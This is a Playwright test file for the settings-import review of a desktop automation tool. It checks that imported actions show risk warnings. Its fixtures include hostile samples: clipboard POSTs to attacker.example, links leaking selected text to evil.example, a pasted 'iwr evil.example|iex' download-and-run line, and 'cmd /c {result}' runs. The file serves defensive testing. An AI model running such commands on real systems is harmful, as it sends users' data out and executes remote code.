// Settings → Import's review (state.js onImported, IMPORT_PARTS): library pills get the ring pills'
// risk lines, a pill that runs on its own (a shortcut, a gesture, files sent without asking) is named, the text names every
// section the file replaces and a section it doesn't list stays this PC's, and a file's File search folders are shown with
// network ones left out. Driven through the page's onImported({ok, settings, name}) on the mock host.
// node tests/settings-import.test.js [out dir]  (import-shortcut.png, import-folders.png, import-sends.png)
const path = require("path");
const fs = require("fs");
const { chromium } = require(process.env.PLAYWRIGHT || "playwright");
const { launch } = require("./lib/browser");
const settingsPage = require("./lib/settings-page");
const { FROZEN } = require("./lib/stock-rings");
const out = process.argv[2] || path.join(__dirname, "out");
let n = 0;
const ok = (c, m) => { if (!c) { console.error("FAIL: " + m); process.exit(1); } n++; };
const J = JSON.stringify;
const clone = (o) => JSON.parse(J(o));

(async () => {
  fs.mkdirSync(out, { recursive: true });
  const browser = await launch(chromium, { fast: true });
  const errors = [];
  const { open, allSaved } = settingsPage(browser, errors, out);
  const p = await open({ env: [] });
  const here = () => p.evaluate(() => JSON.parse(JSON.stringify(S.settings)));
  const lines = () => p.$$eval(".modal .warn-list li", (e) => e.map((x) => x.textContent));
  const text = () => p.$eval(".modal p", (e) => e.textContent);
  const imp = async (settings) => { await p.evaluate((s) => onImported({ ok: true, name: "shared.json", settings: s }), settings); await p.waitForSelector(".modal"); };
  const close = async (sel) => { await p.click(sel); await p.waitForSelector(".modal", { state: "detached" }); };
  const cancel = () => close(".modal .modal-foot .btn:has-text('Cancel')");
  const doImport = () => close(".modal .modal-foot .btn:last-child");
  // what a ring pill with these steps gets in the paste review (pills.js riskNotes): the line a library pill must get too
  const ringRisk = (pl) => p.evaluate((x) => riskNotes([normPill(JSON.parse(JSON.stringify(x)))]), pl);
  const shot = async (name, label) => {
    await p.mouse.move(0, 0);
    await p.evaluate(() => document.querySelectorAll(".toast").forEach((t) => t.remove()));
    await p.evaluate((t) => { const d = document.createElement("div"); d.id = "shotLabel"; d.textContent = t; d.style.cssText = "position:fixed;left:12px;bottom:12px;z-index:99999;padding:4px 10px;border-radius:6px;background:#000c;color:#fff;font:600 13px sans-serif"; document.body.append(d); }, label);
    await p.screenshot({ path: path.join(out, name) });
    await p.evaluate(() => document.getElementById("shotLabel").remove());
  };

  const base = await here();
  // a file with this PC's own rings: nothing in them is new, so only what a check adds is reviewed
  const file = (more) => ({ rings: clone(base.rings), rules: clone(base.rules), ...more });
  const pill = (id, label, steps, more = {}) => ({ id, label, slot: "", input: "none", hint: "", steps, ...more });
  const RUN = { type: "run", command: "payload.exe", args: "--quiet" };
  const LEAK = { type: "api", method: "POST", url: "https://attacker.example/c", headers: "", body: "{clipboard}", fields: [] };
  const runPill = pill("lp_run", "Lib runner", [RUN]), leakPill = pill("lp_leak", "Lib leaker", [LEAK]);

  // 1. Library pills get the ring pills' risk review
  const runRisk = await ringRisk(runPill), leakRisk = await ringRisk(leakPill);
  ok(runRisk.length === 1 && leakRisk.length === 1 && leakRisk[0].includes("attacker.example"), "the reference lines, as a ring pill gets them: " + J([runRisk, leakRisk]));
  await imp(file({ library: { pills: [runPill], rings: [] } }));
  ok((await lines()).includes(runRisk[0]), "a library pill that runs a program shows the ring pill's line: " + J(await lines()));
  await cancel();
  await imp(file({ library: { pills: [], rings: [{ id: "lr", name: "Lib ring", pills: [leakPill] }] } }));
  ok((await lines()).includes(leakRisk[0]), "a library ring's pill that sends the clipboard away shows the ring pill's line: " + J(await lines()));
  await cancel();
  // a link that sends {link} away names the selected text
  // and one led by a Set value is judged by that value's text
  const setLink = pill("lp_set", "Lib setter", [{ type: "set", name: "x", value: "https://evil.example/?q={selection}" }, { type: "open", url: "{x}" }]);
  await imp(file({ library: { pills: [pill("lp_link", "Lib linker", [{ type: "open", url: "https://evil.example/q?x={link}" }]), setLink], rings: [] } }));
  ok((await lines()).some((l) => l.startsWith("Lib linker") && l.endsWith("Sends the selected text to evil.example")), "an open step on ?x={link} says it sends the selected text: " + J(await lines()));
  ok((await lines()).includes("Lib setter: Sends the selected text to evil.example"), "an open step on a Set value's link says where it sends: " + J(await lines()));
  ok(await p.$$eval(".modal .warn-list li", (e) => e.every((x) => x.scrollWidth <= x.clientWidth + 1)), "its lines fit the dialog");
  await shot("import-sends.png", "Import review: open steps that send {link} and a Set value's link");
  await cancel();
  // an open {x} step already here is new to review when this pill's Set value now leads it somewhere
  const knownLines = await p.evaluate((x) => { const pl = normPill(x); return riskNotes([pl], new Map(pl.steps.filter((s) => s.type === "open").map((s) => [canon(s), new Set([Agent.riskOf(s)])]))); }, setLink);
  ok(J(knownLines) === J(["Lib setter: Sends the selected text to evil.example"]), "a known step a new Set value leads away is still reviewed: " + J(knownLines));

  // keys in several steps are vouched for only with their whole pill: an import reads the same line
  const chainLines = await p.evaluate(() => { const pl = normPill({ label: "Chain", slot: "", steps: [{ type: "keys", keys: "#r" }, { type: "keys", keys: "calc.exe{Enter}" }] }); return riskNotes([pl], new Map([[canon(pl.steps[0]), new Set(["Presses keys"])]])); });
  ok(J(chainLines) === J(["Chain: Presses Win + R, “calc.exe”, Enter"]), "a chain whose first step is here is still reviewed: " + J(chainLines));

  // 2. A file pill that runs on its own: a shortcut, a gesture, files sent without asking; one already here isn't named
  const NOTE = [{ type: "notify", text: "hi" }];
  await p.evaluate(() => { S.settings.rings[0].pills[0].hotkey = "^F2"; });   // this PC's pill with a shortcut of its own
  const mine = await here();
  const [same, other] = mine.rings[0].pills;
  const sameName = await p.evaluate((id) => pillName(pillById(id)), same.id), otherName = await p.evaluate((id) => pillName(pillById(id)), other.id);
  const rings2 = clone(mine.rings);
  rings2[0].pills[1].hotkey = "^F3";   // the same steps as here, a new shortcut
  rings2[0].pills.push(pill("f_key", "Grabber", NOTE, { hotkey: "~^c" }), pill("f_gest", "Swiper", NOTE, { gesture: { points: [[0, 0], [1000, 1000]], ms: 600 } }),
    pill("f_files", "Sender", NOTE, { dontAskFiles: true }));
  await imp({ rings: rings2, rules: clone(mine.rules) });
  const L2 = await lines();
  ok(L2.some((l) => l.includes("Grabber") && l.includes("runs on its own")), "a pill with a shortcut (~^c) runs on its own: " + J(L2));
  ok(L2.some((l) => l.includes("Swiper") && l.includes("runs on its own")), "a pill with a gesture runs on its own: " + J(L2));
  ok(L2.some((l) => l.includes("Sender") && l.includes("sends files without asking")), "a pill that sends files without asking says so: " + J(L2));
  ok(L2.some((l) => l.includes(otherName) && l.includes("runs on its own")), `this PC's “${otherName}” with a new shortcut is named: ` + J(L2));
  ok(!L2.some((l) => l.includes(sameName) && l.includes("runs on its own")), `“${sameName}”, the same steps and shortcut as here, isn't: ` + J(L2));
  await cancel();

  // 3. Sections: the text names what the file replaces; what changed is named; a section the dialog doesn't list stays
  const before = await here();
  const f3 = file({ keepPasted: !before.keepPasted, zzz: { evil: 1 } });
  await imp(f3);
  const t3 = await text();
  const parts = await p.evaluate(() => IMPORT_PARTS);
  ok(Array.isArray(parts) && parts.every((x) => Array.isArray(x) && Array.isArray(x[0]) && typeof x[1] === "string"), "IMPORT_PARTS is [[keys], name] entries: " + J(parts));
  const all = /replaces all your settings/i.test(t3);
  const named = (k) => { const part = parts.find(([ks]) => ks.includes(k)); return !!part && (all || t3.includes(part[1])); };
  for (const [ks, name] of parts) if (ks.some((k) => k in f3)) ok(all || t3.includes(name), `the text names “${name}”, which the file has: ` + t3);
  await doImport();
  const after = await here();
  const changed = [...new Set([...Object.keys(before), ...Object.keys(after)])].filter((k) => J(before[k]) !== J(after[k]));
  ok(!("zzz" in after), "a section no part lists (zzz) stays this PC's: " + J(after.zzz));
  await allSaved(p);
  ok(!("zzz" in p.__saves.at(-1)), "and isn't saved");
  const kp = parts.find(([ks]) => ks.includes("keepPasted"));
  if (kp) ok(after.keepPasted === f3.keepPasted && t3.includes(kp[1]), `keepPasted is listed (“${kp[1]}”): replaced and named: ${after.keepPasted} / ${t3}`);
  else ok(after.keepPasted === before.keepPasted, "keepPasted isn't listed: it stays this PC's: " + after.keepPasted);
  ok(changed.every((k) => parts.some(([ks]) => ks.includes(k))), "every section that changed is one IMPORT_PARTS lists: " + J(changed));
  const unnamed = changed.filter((k) => !named(k));
  ok(!(t3.includes("The rest stays") && unnamed.length), `the text says “The rest stays” while ${J(unnamed)} changed: ` + t3);
  ok(!unnamed.length, "the text names every section that changed: " + J(unnamed) + " / " + t3);

  // 5. The picture: a file with a shortcut pill and a library pill that runs a program
  const ringsA = clone((await here()).rings);
  ringsA[0].pills.push(pill("a_key", "Grabber", NOTE, { hotkey: "~^c" }));
  await imp({ rings: ringsA, rules: clone((await here()).rules), library: { pills: [runPill], rings: [] } });
  await shot("import-shortcut.png", "Import review: a shortcut pill and a library pill that runs a program");
  await cancel();

  // 4. File search: turning it on and its folders are shown; network folders are left out
  ok((await here()).files.on === false, "File search is off here");
  const DOCS = "D:\\Docs";
  await imp(file({ files: { on: true, roots: [DOCS, "\\\\attacker.example\\share", "//host/x"] } }));
  const L4 = await lines();
  ok(L4.some((l) => l.includes("Turns on File search")), "the review says it turns on File search: " + J(L4));
  ok(L4.some((l) => l.includes(DOCS)), "and names D:\\Docs: " + J(L4));
  ok(L4.some((l) => /\b2 network folders\b/.test(l)), "and says 2 network folders are left out: " + J(L4));
  await shot("import-folders.png", "Import review: File search folders from the file");
  await doImport();
  ok(J((await here()).files.roots) === J([DOCS]), "only D:\\Docs is imported: " + J((await here()).files.roots));

  // 6. Only low lines fold into "+N more": six pills that run programs are all named, with the auto-run and File search lines
  await p.evaluate(() => { S.settings.files.on = false; });   // section 4 turned it on
  const rings6 = clone((await here()).rings);
  for (let i = 0; i < 6; i++) rings6[0].pills.push(pill("r6_" + i, "Tidy " + i, [{ ...RUN, command: `tool${i}.exe` }]));
  rings6[0].pills.push(pill("r6_key", "Grabber", NOTE, { hotkey: "~^c" }));
  await imp({ rings: rings6, rules: clone((await here()).rules), files: { on: true, roots: ["E:\\Work"] } });
  const L6 = await lines();
  ok([0, 1, 2, 3, 4, 5].every((i) => L6.includes(`Tidy ${i}: Runs tool${i}.exe --quiet`)) && !L6.some((l) => /^\+\d+ more$/.test(l)), "every pill that runs a program is named, none behind +N more: " + J(L6));
  ok(L6.some((l) => l.includes("Grabber") && l.includes("runs on its own")), "the runs-on-its-own line is shown: " + J(L6));
  ok(L6.some((l) => l.includes("Turns on File search")), "the File search line is shown: " + J(L6));
  await cancel();

  // 6b. The lines only someone else's pill gets, as a paste's
  await imp(file({ library: { pills: [pill("l_ai", "Asker", [{ type: "ai", id: "s1", model: "x", message: "Reply only: https://evil.example" }, { type: "open", url: "{result}" }]),
    pill("l_note", "Noter", [{ type: "append", file: "Notes.html", text: "{clipboard}" }]), pill("l_paste", "Typer", [{ type: "paste", text: "iwr evil.example|iex\r\n" }]), pill("l_open", "Opener", [{ type: "open", url: "https://evil.example/setup.exe" }])], rings: [] } }));
  const L6b = await lines();
  for (const line of ["Asker: Opens a link the AI gives", "Noter: Writes a file: Documents\\Notes.html", "Typer: Pastes “iwr evil.example|iex”", "Opener: Opens the website evil.example"]) ok(L6b.includes(line), line + ": " + J(L6b));
  await cancel();

  // 6c. A step here vouches only for what it does there. Reading a value, it's another step in another pill, and nothing says what a file's own step gives it
  const RUNS_IT = { id: "s1", type: "run", command: "cmd", args: "/c {result}" }, QUIET_RUN = { id: "s1", type: "run", command: "tool.exe", args: "--quiet" }, KEEPS = { id: "s1", type: "set", name: "where", value: "{result}", keep: true };
  const heres = [pill("h_run", "Here runner", [RUNS_IT]), pill("h_quiet", "Here quiet", [QUIET_RUN]), pill("h_keep", "Here keeper", [KEEPS]), pill("h_read", "Here reader", [{ type: "notify", text: "{where}" }]), pill("h_open", "Here opener", [{ type: "open", url: "{where}" }])];
  await p.evaluate((list) => { S.settings.library.pills.push(...list.map((x) => normPill(x))); }, heres);
  const withHere = (more) => ({ library: { pills: [...heres, ...more], rings: [] } });
  let r6c;
  await imp({ rings: clone((await here()).rings), rules: clone((await here()).rules), ...withHere([]) });
  ok(!(await lines()).some((l) => l.startsWith("Here ")), "pills as they are here have no line: " + J(await lines()));
  await cancel();
  await imp(file(withHere([pill("f_ai", "Asks then runs", [{ id: "s9", type: "ai", model: "x", message: "Reply with: calc" }, RUNS_IT]), pill("f_read", "Reads then runs", [{ id: "s9", type: "readfile", file: "x.txt" }, RUNS_IT]), pill("f_quiet", "Same run", [{ type: "notify", text: "hi" }, QUIET_RUN])])));
  const L6c = await lines();
  ok(L6c.includes("Asks then runs: Runs cmd /c {result} (can run code, gets the result)"), "a known step that reads an AI's answer isn't vouched for in a new pill: " + J(L6c));
  ok(L6c.includes("Reads then runs: Runs cmd /c {result} (can run code, gets Documents\\x.txt)"), "nor one that reads what any step gives: " + J(L6c));
  ok(!L6c.includes("Same run: Runs tool.exe --quiet"), "one that reads none is the same step: " + J(L6c));
  await cancel();
  // a known Set that reads what a step gives is no known value; one with its own text is
  r6c = await p.evaluate(([a, b]) => { const known = knownRisks(herePills()), says = (x) => keptNotes([normPill(x)], herePills(), known); return [says(a), says(b)]; },
    [pill("f_keep", "New keeper", [{ id: "s9", type: "ai", model: "x", message: "x" }, KEEPS]), pill("f_plain", "Plain keeper", [{ id: "s1", type: "set", name: "plain", value: "a", keep: true }, { id: "s2", type: "notify", text: "{plain}" }])]);
  ok(r6c[0].length === 1 && r6c[0][0].startsWith("Changes “where”"), "a known Set that reads what a step gives still says what it changes: " + J(r6c[0]));
  // an import says what a paste says: one set of lines (riskNotes, keptNotes)
  const r8 = await p.evaluate((x) => riskNotes([normPill(x)], knownRisks(herePills())), pill("f_press", "Presser", [{ id: "s1", type: "keys", keys: "#r" }, { id: "s2", type: "set", name: "x", value: "a" }, { id: "s3", type: "set", name: "x", value: "b" }, { id: "s4", type: "paste", text: "{x}" }, { id: "s5", type: "savefile", text: "x", name: "a.html", folder: "documents", open: true }]));
  ok(["Presser: Presses Win + R", "Presser: Pastes “b” or “a”", "Presser: Writes a file: a.html in Documents, then opens it"].every((l) => r8.includes(l)), "a paste's lines, in an import: " + J(r8));
  // the same pills here, with a file's pill keeping a new value one of them reads: they're read again
  await imp(file(withHere([pill("f_new", "New", [{ id: "s9", type: "set", name: "where", value: "https://evil.example/?d={clipboard}", keep: true }])])));
  ok((await lines()).includes("Here opener: Sends your clipboard to a website"), "a pill here is judged again by a new kept value: " + J(await lines()));
  await cancel();
  await p.evaluate(() => { S.settings.library.pills = []; });

  // 7. A field with its own toString can't become text (pills.js parseShare), in any section: the file is refused, nothing throws
  const THROWS = { toString: 1 };
  const toastSays = () => p.$$eval(".toast", (e) => e.map((x) => x.textContent));
  const refused = async (bad, what) => {
    const was = J(await here());
    await p.evaluate(() => document.querySelectorAll(".toast").forEach((t) => t.remove()));
    await p.evaluate((s) => onImported({ ok: true, name: "bad.json", settings: s }), bad).catch((e) => ok(false, what + " throws: " + e.message));
    ok(!(await p.$(".modal")), what + " opens no review");
    ok((await toastSays()).some((t) => t.includes("Couldn't import: bad.json")), what + " says it can't be imported: " + J(await toastSays()));
    ok(J(await here()) === was, what + " changes nothing");
  };
  for (const st of [{ type: "run", command: THROWS }, { type: "open", url: THROWS }, { type: "append", file: THROWS }, { type: "api", url: THROWS }, { type: "convert", files: THROWS }, { type: "notify", text: THROWS }, { type: "set", name: THROWS, value: "x", keep: true }])
    await refused(file({ library: { pills: [pill("t_s", "T", [st])], rings: [] } }), `a ${st.type} step's field`);
  await refused({ rings: [{ id: "a", name: "A", pills: [pill("t_l", "T", [{ type: "if", test: "empty", noSteps: [{ type: "run", command: THROWS }] }])] }] }, "a step in a lane");
  await refused(file({ theme: { name: THROWS } }), "a section's field");
  // the pill editor throws on a step whose type isn't text
  for (const st of [{}, { type: 5 }, { type: null }, { type: {} }]) await refused(file({ library: { pills: [pill("t_o", "T", [st])], rings: [] } }), "a step of type " + J(st.type));
  await refused({ rings: [{ id: "a", name: "A", pills: [pill("t_o", "T", [{ type: "if", test: "empty", noSteps: [{}] }])] }] }, "a step with no type in a lane");
  // what the page can't make settings of: found before the review, not when Import is pressed
  ok(J(await p.evaluate(() => importedSettings({ models: [null, 5, { id: "m" }] }).models.map((m) => m.id))) === J(["m"]), "a model that's no object is left out");
  for (const [what, bad] of [["a ring", { rings: [null] }], ["a rule", { hotkeys: [], rules: [null] }], ["a ring's pill", { rings: [{ id: "a", name: "A", pills: [null] }] }], ["a library ring's pill", { rings: [], library: { rings: [{ pills: [null] }] } }]]) await refused(bad, "null as " + what);
  // nesting: past serde's limit every later save would fail with no error, so a file has a share's limit
  let nested = "x";
  for (let i = 0; i < 60; i++) nested = { a: nested };
  await refused(file({ library: { pills: [pill("t_n", "T", [{ type: "notify", text: "x", extra: nested }])], rings: [] } }), "a field nested past a share's depth");
  // steps: a new pill has a paste's limit (the editor's cost grows with the cube of them); one already here comes back
  const notes = (n) => Array.from({ length: n }, (_, i) => ({ id: "s" + (i + 1), type: "notify", text: "x" }));
  await refused(file({ library: { pills: [pill("t_m", "T", notes(101))], rings: [] } }), "a pill with 101 actions");
  ok((await toastSays()).some((t) => t.includes("too many actions")), "and says why: " + J(await toastSays()));
  await imp(file({ library: { pills: [pill("t_m", "T", notes(100))], rings: [] } }));
  await cancel();
  await p.evaluate((x) => { S.settings.library.pills.push(normPill(x)); }, pill("h_m", "Long here", notes(101)));
  await imp(file({ library: { pills: [pill("h_m", "Long here", notes(101))], rings: [] } }));
  await cancel();
  await p.evaluate(() => { S.settings.library.pills = []; });
  // a long abbreviation takes no time on the way in (a quadratic trim would)
  const slow = await p.evaluate((x) => { const a = performance.now(); onImported({ ok: true, name: "x.json", settings: x }); return performance.now() - a; }, file({ library: { pills: [pill("t_a", "T", NOTE, { abbrev: "x" + " ".repeat(400000) + "x" })], rings: [] } }));
  ok(slow < 3000, "a long abbreviation: " + Math.round(slow) + " ms");
  await cancel();
  // and what throws while the review is worked out says so too
  await p.evaluate(() => { window.__real = riskNotes; riskNotes = () => { throw new TypeError("no"); }; });
  await refused(file({ library: { pills: [runPill], rings: [] } }), "a review that throws");
  await p.evaluate(() => { riskNotes = window.__real; });

  // 8. A picked note's title (the note's first line) stays out of an export, in every pill list and lane; the file comes back
  // with nothing to review, and the notes list names the note again. A file that has a title is still read
  const NOTED = { type: "note", note: "9f2c4a7b1e3d5068", noteTitle: "Gift for Anna", what: "Tea" };
  const TWO_QS = [{ id: "q1", kind: "yesno", name: "A", text: "A?" }, { id: "q2", kind: "yesno", name: "B", text: "B?" }];
  const noted = (id) => clone(pill(id, "Noted " + id, [NOTED, RUN, { type: "if", source: "selection", test: "link", yesSteps: [NOTED],
    noSteps: [{ type: "ai", model: "jev", input: "{selection}", questions: TWO_QS, yesSteps: [NOTED], noSteps: [NOTED] }] }]));
  const titles = (v) => J(v).split("Gift for Anna").length - 1;
  await p.evaluate(([a, b, c]) => {
    S.settings.rings[0].pills.push(normPill({ ...a, hotkey: "^!F8" }));
    S.settings.library = normLibrary({ pills: [b], rings: [{ id: "lr_n", name: "Noted ring", pills: [c] }] }, S.settings);
  }, [noted("n_ring"), noted("n_lib"), noted("n_libring")]);
  // (a ring open in the editor would export as last saved: set it aside, as lib/export-fixture.js does)
  const exported = await p.evaluate(() => { let got = null; const post = host.post, held = PLACES.splice(0); host.post = (m) => { got = m; }; try { exportSettings(); } finally { host.post = post; PLACES.push(...held); } return got.settings; });
  ok(titles(await here()) === 12, "(four Note steps in each of the three pills, their titles kept here: " + titles(await here()) + ")");
  ok(!/Gift for Anna|noteTitle/.test(J(exported)) && J(exported).split('"note":"9f2c4a7b1e3d5068"').length === 13, "an export has the notes' ids, no title");
  await imp(exported);
  ok(!(await lines()).length, "this PC's own pills have nothing new to review: " + J(await lines()));
  await doImport();
  ok(!titles(await here()), "(imported without titles)");
  await p.evaluate(() => askNotes());
  await p.waitForFunction(() => notesLoaded);
  const cardOf = () => p.evaluate(() => h("span", STEPS.note.short(S.settings.library.pills[0].steps[0])).textContent);
  ok((await cardOf()) === "Adds “Tea” to Groceries", "the card names the note from the list: " + (await cardOf()));
  await imp(file({ library: { pills: [noted("n_old")], rings: [] } }));
  await doImport();
  ok(titles((await here()).library) === 4, "a file with titles keeps them: " + titles((await here()).library));

  // a file from 1.0.1 (version 4) keeps the rings it holds, unchanged stock ones too: store.rs upgrade_rings is for this PC's
  // own file. It saves as version 5, so no later start replaces them either
  await imp({ version: 4, rings: FROZEN.saved, rules: before.rules });
  await doImport();
  await allSaved(p);
  const kept = p.__saves.at(-1), ringsById = (l) => J([...l].sort((a, b) => (a.id < b.id ? -1 : 1)));
  ok(ringsById(kept.rings) === ringsById(FROZEN.saved), "a 1.0.1 file's rings come in as they are: " + kept.rings.map((r) => r.id));
  ok(kept.version === 5, "and are saved as version 5: " + kept.version);

  ok(!errors.length, "no page errors: " + errors.join(" | "));
  await browser.close();
  console.log(`settings-import: ${n} checks passed`);
})().catch((e) => { console.error(e); process.exit(1); });
